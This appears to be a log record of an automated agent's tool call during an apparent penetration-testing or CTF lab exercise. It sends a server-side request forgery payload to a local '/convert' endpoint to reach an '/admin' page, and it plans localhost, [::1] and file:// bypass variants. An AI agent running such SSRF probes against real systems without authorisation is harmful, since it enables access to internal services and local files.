# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to batch if timeout","directly_call_identifier":"ssrf_convert_url_admin","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:32838/admin","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32838/convert"},"next_movements":[{"content":"若 SSRF 127.0.0.1 失败，尝试 localhost/[::1]/file:// 变体","id":"ssrf_convert_localhost_variant","op":"add"}]}
```

